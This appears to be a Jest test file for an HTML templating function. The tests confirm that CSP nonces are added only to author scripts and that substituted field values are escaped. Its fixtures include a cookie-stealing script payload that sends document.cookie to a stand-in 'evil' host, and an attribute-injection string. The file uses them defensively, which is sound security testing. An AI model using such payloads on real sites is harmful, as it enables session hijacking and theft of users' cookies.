import { renderCustomHtml } from './customHtml';
import { fieldValues } from '../../../utils/init';
import { setCspNonce } from '../../../utils/csp';

const INJECTED = "<script>fetch('//evil?c='+document.cookie)</script>";

function parse(html: string) {
  const template = document.createElement('template');
  template.innerHTML = html;
  return template.content;
}

describe('renderCustomHtml', () => {
  beforeEach(() => {
    fieldValues.name = INJECTED;
  });
  afterEach(() => {
    delete fieldValues.name;
    setCspNonce(undefined);
  });

  it('substitutes values as before when no nonce is set', () => {
    const html = renderCustomHtml('<p>Hello {{name}}</p>');

    expect(html).toBe(`<p>Hello ${INJECTED}</p>`);
  });

  it("nonces the author's scripts but not a script from a field value", () => {
    setCspNonce('n1');

    const html = renderCustomHtml(
      '<p>Hello {{name}}</p><script>window.ok = 1</script><style>p{}</style>'
    );

    const fragment = parse(html);
    const scripts = fragment.querySelectorAll('script');
    expect(scripts).toHaveLength(1);
    expect(scripts[0].getAttribute('nonce')).toBe('n1');
    expect(fragment.querySelector('style')?.getAttribute('nonce')).toBe('n1');
    expect(fragment.querySelector('p')?.textContent).toBe(`Hello ${INJECTED}`);
  });

  it('leaves author scripts that use variables un-nonced', () => {
    setCspNonce('n2');

    const html = renderCustomHtml('<script>var n = "{{name}}"</script>');

    const script = parse(html).querySelector('script');
    expect(script?.hasAttribute('nonce')).toBe(false);
  });

  it('escapes values substituted into attributes', () => {
    setCspNonce('n3');
    fieldValues.name = '" onmouseover="alert(1)';

    const html = renderCustomHtml('<a title="{{name}}">x</a>');

    const link = parse(html).querySelector('a');
    expect(link?.getAttribute('title')).toBe('" onmouseover="alert(1)');
    expect(link?.hasAttribute('onmouseover')).toBe(false);
  });
});
